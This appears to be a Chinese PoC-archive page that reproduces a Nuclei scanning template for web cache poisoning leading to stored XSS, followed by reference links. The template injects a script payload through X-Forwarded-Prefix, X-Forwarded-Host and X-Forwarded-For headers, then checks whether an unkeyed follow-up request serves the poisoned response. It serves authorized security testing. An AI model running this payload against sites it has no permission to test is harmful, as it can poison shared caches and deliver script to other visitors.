---
title: 'cache-poisoning-xss: Cache Poisoning - Stored XSS'
cve: ''
severity: 高危
type: ''
vendor: ''
product: cache poisoning xss
published: '2025-09-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/cache-poisoning-xss.yaml
biupoc_url: https://poc.biu.life/ti/LhSUVLNSf1Oy22EqBpoW1l8YW03-1ahtNpfjnNTQWPuc-clLle0Dw7gTLLYydhFKcpTVIIby6LI_j29eGgHZtw
references:
- https://www.akamai.com/blog/security/http-cache-poisoning-advisory
- https://www.invicti.com/learn/web-cache-poisoning
- https://hackerone.com/reports/1760213
- https://www.vaadata.com/en/blog/web-cache-poisoning-attacks-and-security-best-practices/
- https://labs.withsecure.com/advisories/plone-cms-cache-poisoning-xss-vulnerability
- https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws
- https://portswigger.net/research/practical-web-cache-poisoning
- https://snyk.io/blog/cache-poisoning-in-popular-open-source-packages/
- https://ian.nl/blog/cache-poisoning-xss
- https://www.hackthebox.com/blog/business-ctf-2022-felonious-forums-write-up
---

# cache-poisoning-xss: Cache Poisoning - Stored XSS

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LhSUVLNSf1Oy22EqBpoW1l8YW03-1ahtNpfjnNTQWPuc-clLle0Dw7gTLLYydhFKcpTVIIby6LI_j29eGgHZtw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：cache poisoning xss
- **收录日期**：2025-09-01
- **PoC 状态**：Public

## 描述

Cache Poisoning leads to Stored XSS.

## PoC

```yaml
id: cache-poisoning-xss

info:
  name: Cache Poisoning - Stored XSS
  author: melbadry9,xelkomy,akincibor
  severity: high
  description: Cache Poisoning leads to Stored XSS.
  reference:
    - https://blog.melbadry9.xyz/fuzzing/nuclei-cache-poisoning
    - https://portswigger.net/research/practical-web-cache-poisoning
    - https://portswigger.net/web-security/web-cache-poisoning
  classification:
    cwe-id: CWE-80
  metadata:
    max-request: 2
  tags: cache,generic,xss,vuln
variables:
  cache_key: "{{to_lower(rand_base(6))}}"
  cache_header: "{{to_lower(rand_base(6))}}"
  xss_payload: '"></script><script>alert(document.domain);</script>'

http:
  - raw:
      - |
        GET /?{{cache_key}}=1 HTTP/1.1
        Host: {{Hostname}}
        X-Forwarded-Prefix: {{cache_header}}.xfp{{xss_payload}}
        X-Forwarded-Host: {{cache_header}}.xfh{{xss_payload}}
        X-Forwarded-For: {{cache_header}}.xff{{xss_payload}}
      - |
        GET /?{{cache_key}}=1 HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - contains(body_2, cache_header)
          - contains(body_2, xss_payload)
        condition: and
# digest: 4a0a0047304502202f5b2caf9db4ba1220a65841267c6f924def021b30d94c0a968f4572c55f6e11022100fdf972bd46c225d7e5957f5566eb4323fb6636017902afbc6f213b35ba9c2916:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cache-poisoning-xss-cache-poisoning-stored-xss.yaml`](../../pocs/2025/2025_cache-poisoning-xss-cache-poisoning-stored-xss.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/cache-poisoning-xss.yaml
- https://www.akamai.com/blog/security/http-cache-poisoning-advisory
- https://www.invicti.com/learn/web-cache-poisoning
- https://hackerone.com/reports/1760213
- https://www.vaadata.com/en/blog/web-cache-poisoning-attacks-and-security-best-practices/
- https://labs.withsecure.com/advisories/plone-cms-cache-poisoning-xss-vulnerability
- https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws
- https://portswigger.net/research/practical-web-cache-poisoning
- https://snyk.io/blog/cache-poisoning-in-popular-open-source-packages/
- https://ian.nl/blog/cache-poisoning-xss
- https://www.hackthebox.com/blog/business-ctf-2022-felonious-forums-write-up
